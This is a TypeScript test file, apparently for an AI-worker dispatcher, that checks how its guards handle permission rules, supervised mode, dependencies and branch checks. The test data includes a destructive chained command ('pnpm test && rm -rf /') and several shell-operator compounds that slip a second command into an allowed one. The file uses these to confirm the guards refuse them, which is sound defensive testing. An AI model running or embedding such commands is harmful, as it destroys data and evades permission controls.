  const frontierTask = (overrides: Partial<Task> = {}): Task =>
    baseTask({ lane: LANE.FRONTIER, tier: 'medium', ...overrides });

  it('blocks the task, naming both rules, before any slot is considered', () => {
    const result = evaluateGuards(
      frontierTask({ testCommand: 'pnpm test:hooks scripts/x.test.ts' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: projectRules('Bash(pnpm test:hooks:*)'),
        grantedAllow: frontierGrants('Bash(pnpm test:hooks scripts/x.test.ts:*)'),
      },
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'permission-conflict');
      assert.ok(
        result.comment.includes('Bash(pnpm test:hooks:*)'),
        'the settings rule must be named',
      );
      assert.ok(
        result.comment.includes('Bash(pnpm test:hooks scripts/x.test.ts:*)'),
        'the grant it would revoke must be named too',
      );
    }
  });

  it('launches a task whose declared command no settings rule swallows', () => {
    const result = evaluateGuards(
      frontierTask({ testCommand: 'pnpm --filter aurora-back test' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: projectRules(
          'Bash(pnpm test:hooks:*)',
          'Bash(pnpm --filter aurora-back test:*)',
        ),
        grantedAllow: frontierGrants('Bash(pnpm --filter aurora-back test:*)'),
      },
      [],
    );
    assert.equal(result.kind, 'launch');
  });

  // A non-covered scoping of a FILE tool is a conflict only when the deny that cancels it would
  // reach INSIDE the slot — that deny is what takes away the worker's ability to open a file there.
  // A scoping that only reaches outside the slot is denied like any other rule, which is the point.
  // Parametrized over all three FILE_TOOLS (not just Edit), each with a granted list that does NOT
  // grant that tool, so the case always falls through to `denyReachesInsideSlot`.
  const fileToolGrants: Record<'Read' | 'Edit' | 'Write', string[]> = {
    Read: ['Edit(./**)', 'Write(./**)', 'Bash(openspec:*)'],
    Edit: ['Read', 'Write(./**)', 'Bash(openspec:*)'],
    Write: ['Read', 'Edit(./**)', 'Bash(openspec:*)'],
  };

  for (const tool of ['Read', 'Edit', 'Write'] as const) {
    // `${tool}(~/**)` is a THIRD shape here, distinct from a relative glob (narrows a slot
    // directory) and a bare/unscoped rule (takes the tool away wholesale): the slot lives inside
    // the home directory (root CLAUDE.md, "Worktree location"), so a bare "~" wildcard is a
    // SUPERSET that reaches back into the slot too — it is not an exit like "/" or "..".
    for (const rule of [
      `${tool}(frontend/**)`,
      `${tool}(**)`,
      `${tool}(./**)`,
      tool,
      `${tool}(~/**)`,
    ]) {
      it(`blocks a settings rule whose deny would disable a file tool inside the slot: ${rule}`, () => {
        const result = evaluateGuards(
          frontierTask(),
          emptyBoard,
          freeSlots(),
          DEFAULT_DISPATCH_LIMITS,
          {
            settingsAllow: projectRules(rule),
            grantedAllow: fileToolGrants[tool],
          },
          [],
        );
        assert.equal(result.kind, 'block');
        if (result.kind === 'block') {
          assert.equal(result.reason, 'permission-conflict');
          assert.ok(result.comment.includes(rule));
        }
      });
    }
  }

  for (const tool of ['Read', 'Edit', 'Write'] as const) {
    // A scoped home path (`~/notes/**`) is NOT the same shape as the bare `~/**` above: it names a
    // sibling directory, not the slot, so it stays in the "only reaches outside" group.
    for (const rule of [`${tool}(/etc/**)`, `${tool}(~/notes/**)`, `${tool}(../**)`]) {
      it(`lets a file-tool scoping that only reaches outside the slot fall through to a deny: ${rule}`, () => {
        const result = evaluateGuards(
          frontierTask(),
          emptyBoard,
          freeSlots(),
          DEFAULT_DISPATCH_LIMITS,
          {
            settingsAllow: projectRules(rule),
            grantedAllow: [`${tool}(./**)`, 'Bash(openspec:*)'],
          },
          [],
        );
        assert.equal(result.kind, 'launch');
      });
    }
  }

  // A USER-file path scoping is relative to the home directory, not to the slot, so the lane's
  // slot-scoped `Edit(./**)` does not cover it — it only looks like it does once the `./` is
  // normalised away. The lane cannot express "everything under $HOME", so the launch cannot make
  // this rule safe: it is a conflict a person resolves.
  for (const rule of ['Edit', 'Edit(**)', 'Edit(./**)']) {
    it(`blocks a user-file rule with no path scoping of its own: ${rule}`, () => {
      const result = evaluateGuards(
        frontierTask(),
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        {
          settingsAllow: userRules(rule),
          grantedAllow: frontierGrants(),
        },
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'permission-conflict');
        assert.ok(result.comment.includes(rule));
      }
    });
  }

  // Defect 1 (T-10): a RELATIVE user-file path rule (its own scoping, not bare) is STILL
  // home-relative, not slot-relative — it must block the same way the bare forms above do, not read
  // as covered by the lane's slot-scoped `Edit(./**)`.
  it('blocks a user-file rule scoped to a RELATIVE path, not just a bare one', () => {
    const result = evaluateGuards(
      frontierTask(),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: userRules('Edit(Documents/**)'),
        grantedAllow: frontierGrants(),
      },
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'permission-conflict');
      assert.ok(result.comment.includes('Edit(Documents/**)'));
    }
  });

  // Defect 3 (T-10): PATH_TOOLS includes Glob and Grep, not just the FILE_TOOLS that "open" a file —
  // the conflict text must name the real tool and the real action, not claim the worker cannot open
  // a file when the tool in question searches or lists paths instead.
  for (const tool of ['Glob', 'Grep'] as const) {
    it(`names the real tool for a bare user-file rule on ${tool}, not "abrir un fichero"`, () => {
      const result = evaluateGuards(
        frontierTask(),
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        {
          settingsAllow: userRules(tool),
          grantedAllow: ['Read', 'Edit(./**)', 'Write(./**)', 'Bash(openspec:*)'],
        },
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.ok(result.comment.includes(tool), `comment must name ${tool}`);
        assert.ok(
          !result.comment.includes('abrir ficheros') && !result.comment.includes('abrir un fichero'),
          'comment must not claim the conflict is about opening a file',
        );
      }
    });
  }

  // Unless the lane grants that tool BARE, which is the one grant that does reach outside the slot.
  it('accepts a user-file rule for a tool the lane grants bare', () => {
    const result = evaluateGuards(
      frontierTask(),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: userRules('Read', 'Read(**)'),
        grantedAllow: frontierGrants(),
      },
      [],
    );
    assert.equal(result.kind, 'launch');
  });

  // It used to be frontier-only, on the reading that `--bare` made the local lane load no settings
  // file at all. Measured wrong (T-5, 2026-09-07): `--bare` skips hooks, LSP, plugin sync,
  // auto-memory, keychain reads and `CLAUDE.md` discovery — not settings. The local lane now passes
  // `--setting-sources user` and composes the same deny list, so the same overlap with no safe
  // answer is reachable on it, and the same guard decides it before a slot is taken.
  it('fires on the local lane too: a user-file rule broader than its per-task test grant', () => {
    const result = evaluateGuards(
      baseTask({ testCommand: 'pnpm test:hooks scripts/x.test.ts' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: userRules('Bash(pnpm test:hooks:*)'),
        grantedAllow: ['Read', 'Edit(./**)', 'Bash(pnpm test:hooks scripts/x.test.ts:*)'],
      },
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'permission-conflict');
      assert.ok(result.comment.includes('Bash(pnpm test:hooks:*)'));
    }
  });

  // And it stays silent when the loaded user file grants nothing the lane does not already cover —
  // the shape of this machine, whose user file declares an empty `permissions.allow`.
  it('launches a local task whose user file adds nothing the lane does not grant', () => {
    const result = evaluateGuards(
      baseTask({ testCommand: 'pnpm --filter aurora-back test' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: [],
        grantedAllow: ['Read', 'Edit(./**)', 'Bash(pnpm --filter aurora-back test:*)'],
      },
      [],
    );
    assert.equal(result.kind, 'launch');
  });

  it('runs after the triage checks — a refused test command is still the reason', () => {
    const result = evaluateGuards(
      frontierTask({ testCommand: 'pnpm test && rm -rf /' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      {
        settingsAllow: projectRules('Bash(pnpm test:hooks:*)'),
        grantedAllow: ['Bash(pnpm test:hooks x:*)'],
      },
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'refused-test-command');
    }
  });

  it('is a no-op when the caller passes no composition (the local-lane path)', () => {
    assert.equal(
      evaluateGuards(frontierTask(), emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [])
        .kind,
      'launch',
    );
  });
});

describe('grantCovers', () => {
  it('covers a longer command line under the same prefix', () => {
    assert.equal(grantCovers('Bash(openspec:*)', 'Bash(openspec status:*)'), true);
  });

  // T-7: the granted rule is the exact-form half of the pair the lane ships (no trailing `:*`,
  // so it is not `isDeadBashRule`) — its base has no trailing space, so the remainder after the
  // match is empty and coverage holds without needing a boundary character.
  it('reads a mid-rule * as a wildcard', () => {
    assert.equal(
      grantCovers('Bash(pnpm --filter * test)', 'Bash(pnpm --filter aurora-back test:*)'),
      true,
    );
  });

  // R3a: a prefix match is not coverage on its own. `Bash(git status:*)` matches the string
  // `git statusfoo`, which is a different command, and it matches `git status && fd .`, which is
  // TWO — the second of them a command the lane spent its deny list refusing.
  it('refuses a prefix that resumes mid-token', () => {
    assert.equal(grantCovers('Bash(git status:*)', 'Bash(git statusfoo:*)'), false);
  });

  for (const compound of [
    'Bash(git status && fd .:*)',
    'Bash(git status || fd .:*)',
    'Bash(git status; fd .:*)',
    'Bash(git status | sh:*)',
    'Bash(git status $(fd .):*)',
    'Bash(git status > out:*)',
    'Bash(git status < in:*)',
  ]) {
    it(`refuses a candidate carrying a shell operator: ${compound}`, () => {
      assert.equal(grantCovers('Bash(git status:*)', compound), false);
    });
  }

  // R3b: `./**` and `**` are the same scope, and the lane spells it `./**` because the cwd is the
  // slot. Without the normalization every project `Edit(<dir>/**)` read as uncovered, and the deny
  // composed for it would have taken away the worker's write access to that directory.
  it('normalizes a leading ./ on both sides of a path rule', () => {
    assert.equal(grantCovers('Edit(./**)', 'Edit(frontend/**)'), true);
    assert.equal(grantCovers('Edit(**)', 'Edit(./frontend/**)'), true);
  });

  it('does not apply the command-shaped checks to a path rule', () => {
    assert.equal(grantCovers('Read', 'Read(frontend/src/**)'), true);
  });

  it('a bare tool rule is covered by nothing narrower', () => {
    assert.equal(grantCovers('Edit(./**)', 'Edit'), false);
  });

  // R11: `:` separates a pnpm script name from its subcommand, so it is a token boundary exactly
  // like a space. Reading it as mid-token made `Bash(pnpm --filter * test)` NOT cover
  // `Bash(pnpm --filter aurora-back test:extra:*)`, and a rule the lane does grant was then
  // composed into the deny list — where it revoked the grant it duplicated.
  it('treats a colon as a token boundary, like a space', () => {
    assert.equal(
      grantCovers('Bash(pnpm --filter * test)', 'Bash(pnpm --filter aurora-back test:extra:*)'),
      true,
    );
    assert.equal(grantCovers('Bash(pnpm test:*)', 'Bash(pnpm test:hooks x:*)'), true);
  });

  // A granted base whose own trailing boundary was consumed by the wildcard (`Bash(git *)` → `git `)
  // has already matched at a boundary: what follows is an argument list, not the rest of a token.
  it('accepts the remainder when the granted base itself ends at a boundary', () => {
    assert.equal(grantCovers('Bash(git *)', 'Bash(git status:*)'), true);
  });

  // R11: `./` normalisation turns the lane's `Edit(./**)` into an empty base, which then matched
  // ANY path — `../**` included, the one relative scoping that is emphatically outside the slot.
  it('does not cover a scoping that climbs out of the working directory', () => {
    assert.equal(grantCovers('Edit(./**)', 'Edit(../**)'), false);
    assert.equal(grantCovers('Edit(**)', 'Edit(../../etc/**)'), false);
  });
});

// A deny is matched by Claude Code as a RAW prefix — no token boundary, no shell-operator opinion —
// so "would a deny for this rule revoke that grant?" is a different question from "does that grant
// already cover this rule?". Asking the strict one in the deny direction let a BROAD settings rule
// read as unrelated to the narrow grant it swallows, and it was then emitted as a deny that killed
// the grant.
describe('denyWouldRevoke', () => {
  it('reads the deny as a raw prefix, with no token boundary required', () => {
    assert.equal(denyWouldRevoke('Bash(pnpm test:*)', 'Bash(pnpm test:hooks x:*)'), true);
    assert.equal(denyWouldRevoke('Bash(pnpm *)', 'Bash(pnpm --filter * test)'), true);
  });

  it('does not care that the grant carries a shell operator: a deny still matches it', () => {
    assert.equal(denyWouldRevoke('Bash(git status:*)', 'Bash(git status && fd .:*)'), true);
  });

  it('is false when the prefix does not reach the grant at all', () => {
    assert.equal(denyWouldRevoke('Bash(pnpm test:*)', 'Bash(pnpm --filter * test)'), false);
    assert.equal(denyWouldRevoke('Edit(/etc/**)', 'Edit(./**)'), false);
  });

  it('a bare deny revokes every scoping of that tool; a scoped deny does not revoke a bare grant', () => {
    assert.equal(denyWouldRevoke('Edit', 'Edit(./**)'), true);
    assert.equal(denyWouldRevoke('Read(/etc/**)', 'Read'), false);
  });
});

// T-7: measured 2026-09-07 (Claude Code 2.1.263, `claude -p` probes, `--setting-sources user`
// with 0 allow rules, `--permission-mode dontAsk`, non-read-only `mkdir` commands). A Bash rule
// combining a mid-rule `*` with a trailing `:*` matches NOTHING — the five frontier-lane rules
// this shape used to describe (`Bash(pnpm --filter * test:*)` and its four siblings) were dead.
describe('isDeadBashRule', () => {
  it('flags a mid-rule * combined with a trailing :* suffix — the measured dead shape', () => {
    assert.equal(isDeadBashRule('Bash(pnpm --filter * test:*)'), true);
    assert.equal(isDeadBashRule('Bash(mkdir * end:*)'), true);
  });

  it('does not flag the exact-form / with-arguments glob pair the fix replaces it with', () => {
    assert.equal(isDeadBashRule('Bash(pnpm --filter * test)'), false);
    assert.equal(isDeadBashRule('Bash(pnpm --filter * test *)'), false);
  });

  it('does not flag an ordinary trailing :* rule with no mid-rule wildcard', () => {
    assert.equal(isDeadBashRule('Bash(git status:*)'), false);
    assert.equal(isDeadBashRule('Bash(openspec:*)'), false);
  });

  it('ignores non-Bash rules, including a bare tool rule and a path glob', () => {
    assert.equal(isDeadBashRule('Read'), false);
    assert.equal(isDeadBashRule('Edit(./**)'), false);
  });
});

describe('findPermissionConflict', () => {
  const laneGrants = ['Read', 'Edit(./**)', 'Bash(pnpm --filter * test)'];

  // The shape that made this a finding: the settings rule is broader than the grant, the strict
  // coverage predicate said "unrelated", and the launch denied it — revoking the grant.
  it('reports a settings rule broader than a granted one as a conflict, in either spelling', () => {
    assert.deepEqual(findPermissionConflict(projectRules('Bash(pnpm *)'), laneGrants), {
      kind: 'broader',
      rule: 'Bash(pnpm *)',
      granted: 'Bash(pnpm --filter * test)',
    });
    assert.deepEqual(
      findPermissionConflict(projectRules('Bash(pnpm test:*)'), ['Bash(pnpm test:hooks x:*)']),
      {
        kind: 'broader',
        rule: 'Bash(pnpm test:*)',
        granted: 'Bash(pnpm test:hooks x:*)',
      },
    );
  });

  // The case only the raw predicate catches: the project's `Bash(pnpm test:hooks:*)` is a raw prefix
  // of a task whose declared command is `pnpm test:hooks-extra`, so denying it kills that grant —
  // even though the extra text resumes mid-token and the strict coverage predicate reads the two
  // rules as unrelated. Asked strictly in this direction, the launch emitted the deny.
  it('reports a rule that only revokes a grant as a RAW prefix, mid-token included', () => {
    assert.deepEqual(
      findPermissionConflict(projectRules('Bash(pnpm test:hooks:*)'), [
        'Bash(pnpm test:hooks-extra:*)',
      ]),
      {
        kind: 'broader',
        rule: 'Bash(pnpm test:hooks:*)',
        granted: 'Bash(pnpm test:hooks-extra:*)',
      },
    );
  });

  it('is null when every rule is either covered or safely deniable', () => {
    assert.equal(
      findPermissionConflict(
        projectRules('Bash(pnpm --filter aurora-back test:*)', 'Bash(fd:*)'),
        laneGrants,
      ),
      null,
    );
  });

  // Defect 1 (T-10): a user-file rule scoped to a RELATIVE path is still home-relative, not
  // slot-relative — the `./` normalization strips the lane's `Edit(./**)` down to an empty base,
  // which then wrongly reads as a prefix of "Documents" too. Only a bare grant reaches far enough
  // outside the slot to cover a user-file rule, scoped or not.
  it('reports a RELATIVE user-file path rule as a file-tool conflict, not covered by a slot grant', () => {
    assert.deepEqual(findPermissionConflict(userRules('Edit(Documents/**)'), ['Edit(./**)']), {
      kind: 'file-tool',
      rule: 'Edit(Documents/**)',
    });
  });

  // Defect 4 (T-10): the CLASS of the conflict, not just the guard-level reason, must be `file-tool`
  // for a bare user-file rule the lane only grants scoped.
  it('reports a bare user-file rule as a file-tool conflict (asserted by kind, not just reason)', () => {
    assert.deepEqual(findPermissionConflict(userRules('Edit'), ['Edit(./**)']), {
      kind: 'file-tool',
      rule: 'Edit',
    });
  });

  // Fix-round regression (code-review, T-10): the point-1 fix must stay scoped to a rule whose base
  // does NOT already read as leaving the working directory. A user-file rule that is ALREADY
  // unambiguous about pointing outside the slot (absolute, "~/subdir", "..") must still fall through
  // to the ordinary coverage/deny path — the SAME `null` a `project`-sourced rule of the identical
  // shape gets (see the parallel `projectRules` loop in the guard-1b suite above) — not be force-
  // blocked just for being "user"-sourced. Forcing a block here would refuse a task over a settings
  // rule that never touched the slot at all.
  it('is null for a user-file rule that already reads as leaving the working directory', () => {
    assert.equal(findPermissionConflict(userRules('Edit(/etc/**)'), ['Edit(./**)']), null);
    assert.equal(findPermissionConflict(userRules('Edit(~/notes/**)'), ['Edit(./**)']), null);
    assert.equal(findPermissionConflict(userRules('Edit(../**)'), ['Edit(./**)']), null);
  });

  // The bare home wildcard is the one "leaving" shape that must still block — via the SAME
  // `denyReachesInsideSlot` mechanism a `project`-sourced `~/**` rule blocks through (defect 2),
  // because the slot lives inside home and this one genuinely reaches back into it.
  it('still reports a bare user-file "~/**" rule as a file-tool conflict, via denyReachesInsideSlot', () => {
    assert.deepEqual(findPermissionConflict(userRules('Edit(~/**)'), ['Edit(./**)']), {
      kind: 'file-tool',
      rule: 'Edit(~/**)',
    });
  });
});

// ── Guard 2: Complex on local ─────────────────────────────────────────────────

describe('evaluateGuards — guard 2: Complex on local', () => {
  it('blocks tier:complex + lane:local', () => {
    const task = baseTask({ tier: 'complex', lane: LANE.LOCAL });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'complex-on-local');
      assert.match(result.comment, /frontier/i);
    }
  });

  it('does not block tier:complex + lane:frontier', () => {
    const task = baseTask({ tier: 'complex', lane: LANE.FRONTIER });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });
});

// ── Guard 0: supervised mode ──────────────────────────────────────────────────

describe('evaluateGuards — guard 0: supervised mode', () => {
  it('blocks a mode:supervised task, naming both ways out', () => {
    const task = baseTask({ mode: MODE.SUPERVISED });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'supervised-mode');
      assert.match(result.comment, /supervised/i);
      assert.match(result.comment, /sesión/i);
      assert.match(result.comment, /mode:headless/);
    }
  });

  // `--add-label` APPENDS rather than replacing — following "relabel mode:headless" literally
  // would leave BOTH `mode:` labels on the task. The comment must state the exact edit instead of
  // an instruction a person could follow into that trap.
  it('names the exact edit — --remove-label AND --add-label in the same command — never --add-label alone', () => {
    const task = baseTask({ mode: MODE.SUPERVISED });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.match(result.comment, /--remove-label mode:supervised/);
      assert.match(result.comment, /--add-label mode:headless/);
    }
  });

  it('blocks a mode:supervised task with an unfinished dependency, rather than waiting for it', () => {
    const board: Board = {
      tasksById: { 'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.IN_PROGRESS }) },
    };
    const task = baseTask({ mode: MODE.SUPERVISED, dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'supervised-mode');
    }
  });

  it('does not block a mode:headless task', () => {
    const task = baseTask({ mode: MODE.HEADLESS });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });

  // Evaluation order: a mode:supervised task has exactly ONE true verdict, regardless of what else
  // is wrong with it — the task never needed any other guard's contract in the first place (its
  // verification is not a dispatchable command at all), so no other guard may report first.
  describe('wins over every other guard, even one that would also block', () => {
    it('over guard 1 (missing Test command)', () => {
      const task = baseTask({ mode: MODE.SUPERVISED, testCommand: null });
      const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'supervised-mode');
      }
    });

    it('over guard 1c (a declared hard-list path)', () => {
      const task = baseTask({ mode: MODE.SUPERVISED, filesToTouch: ['package.json'] });
      const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'supervised-mode');
      }
    });

    it('over guard 1e (a declared supervised-only path)', () => {
      const task = baseTask({
        mode: MODE.SUPERVISED,
        filesToTouch: ['packages/core-back/src/index.ts'],
      });
      const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'supervised-mode');
      }
    });
  });
});

// ── Guard 3: dependencies (wait vs block) ─────────────────────────────────────

describe('evaluateGuards — guard 3: dependencies', () => {
  it('waits (requeues) when a known dependency is not yet Done', () => {
    const board: Board = {
      tasksById: {
        'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.IN_PROGRESS }),
      },
    };
    const task = baseTask({ dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'wait');
    if (result.kind === 'wait') {
      assert.equal(result.reason, 'dependency-not-done');
    }
  });

  it('proceeds past guard 3 when every dependency is Done', () => {
    const board: Board = {
      tasksById: {
        'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.DONE }),
      },
    };
    const task = baseTask({ dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'launch');
  });

  it('blocks (does not requeue) an unresolvable dependency id', () => {
    const task = baseTask({ dependsOn: ['T-does-not-exist'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'unknown-dependency');
      assert.match(result.comment, /dependencia desconocida/i);
    }
  });

  // The assignee filter decides which task a machine SELECTS, never which dependency it can see:
  // guard 3 resolves a dependency against the whole board, whoever owns it.
  it('passes when the dependency is assigned to another developer and Done on the board', () => {
    const board: Board = {
      tasksById: {
        'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.DONE, assignees: ['@bo'] }),
      },
    };
    const task = baseTask({ assignees: ['@ana'], dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'launch');
  });

  it('waits when the dependency is assigned to another developer and still To Do', () => {
    const board: Board = {
      tasksById: {
        'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.TO_DO, assignees: ['@bo'] }),
      },
    };
    const task = baseTask({ assignees: ['@ana'], dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'wait');
  });
});

// ── Guard 4: security path on local ───────────────────────────────────────────

describe('evaluateGuards — guard 4: security path on local', () => {
  it('blocks a local-lane task declaring a file under a security path', () => {
    const securityFile = SECURITY_PATH_PATTERNS[0];
    const task = baseTask({
      lane: LANE.LOCAL,
      filesToTouch: [`backend/src/${securityFile}foo.ts`],
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'security-path-on-local');
    }
  });

  it('does not block the same declared file on the frontier lane', () => {
    const securityFile = SECURITY_PATH_PATTERNS[0];
    const task = baseTask({
      lane: LANE.FRONTIER,
      filesToTouch: [`backend/src/${securityFile}foo.ts`],
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });
});

// ── Guard 4b: a subtask's parent branch missing from the remote (T-14, 2026-09-08) ──
//
// T-4.1 measured the cost of NOT having this guard: the dispatcher branched a subtask off
// `origin/main` because its parent's branch was not on the remote yet (`slots.ts`'s own silent
// fallback), the worker finished correctly, and the close then failed `scope-check-failed` diffing
// against a ref dispatch never created — a whole frontier run lost to a problem this guard now
// catches before a slot is ever taken.
//
// Placed (and tested) AFTER guard 4 on purpose — see `checkParentBranchOnRemote`'s doc comment in
// `guards.ts`: the security refusal must never be masked by an actionable-looking "push a branch"
// message.

describe("evaluateGuards — guard 4b: a subtask's parent branch missing from the remote", () => {
  it('blocks a subtask whose parent branch is not on the remote, naming the missing branch', () => {
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
    ]);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-parent-branch');
      assert.match(result.comment, /task\/T-4/);
    }
  });

  it('launches a subtask whose parent branch IS on the remote', () => {
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
      'task/T-4',
    ]);
    assert.equal(result.kind, 'launch');
  });

  it('never checks the remote at all for a top-level task (no parentId)', () => {
    const task = baseTask();
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'launch');
  });

  it('reports the missing parent branch AFTER an unmet dependency (guard 3 now runs first)', () => {
    const board: Board = {
      tasksById: { 'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.TO_DO }) },
    };
    const task = baseTask({ parentId: 'T-4', dependsOn: ['T-2'] });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
    ]);
    assert.equal(result.kind, 'wait');
    if (result.kind === 'wait') {
      assert.equal(result.reason, 'dependency-not-done');
    }
  });

  // F5: the security refusal must never be masked by the missing-parent-branch message — a person
  // fixing "push the branch" and re-queueing would otherwise only discover the REAL, unfixable
  // (by them) refusal on the second attempt.
  it('reports the security path before the missing parent branch, never the other way round', () => {
    const securityFile = SECURITY_PATH_PATTERNS[0];
    const task = baseTask({
      lane: LANE.LOCAL,
      filesToTouch: [`backend/src/${securityFile}foo.ts`],
      parentId: 'T-4',
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
    ]);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'security-path-on-local');
    }
  });

  it('still reports the missing parent branch before the attempts-exhausted check', () => {
    const task = baseTask({ parentId: 'T-4', attempts: 3 });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
    ]);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-parent-branch');
    }
  });

  // T-52: the Worktree Gate now mandates `task/T-nn` for any task on the board, interactive or
  // dispatched, so a subtask launches once ITS PARENT's `task/<parentId>` branch is on the remote —
  // no separate declaration needed.
  it("launches a subtask whose parent's task/<parentId> branch is on the remote", () => {
    const board: Board = {
      tasksById: {
        'T-4': baseTask({ id: 'T-4' }),
      },
    };
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
      'task/T-4',
    ]);
    assert.equal(result.kind, 'launch');
  });

  // The failure names the candidates found on the remote, not just
  // the branch that was tried.
  it('names the candidate remote branches in the block comment when the base is missing', () => {
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
      'wip-T-4-rescue',
    ]);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-parent-branch');
      assert.match(result.comment, /wip-T-4-rescue/);
    }
  });

  it('says explicitly when no candidate branch was found either', () => {
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, [
      'main',
    ]);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.match(result.comment, /ninguna rama/i);
    }
  });

  // T-52 fix round B3: this guard used to also read `board.complete`/`board.tasksById` (T-15's
  // declared-branch chain — a transient board-read failure could make a real declaration look
  // absent), so an INCOMPLETE board read a subtask's missing base as "wait", not "block". Now that
  // `resolveTaskBase` resolves purely off `task.parentId` and the live `remoteBranches` — never the
  // board — board completeness has no bearing on the answer at all: it must block exactly the same
  // whether the board read that pass was complete, incomplete, or the `complete` field is absent
  // entirely. A guard that still waited here would leave a subtask stuck in `Queued` forever on a
  // board read that fails persistently, even with `task/<parentId>` published and the resolution
  // fully determined.
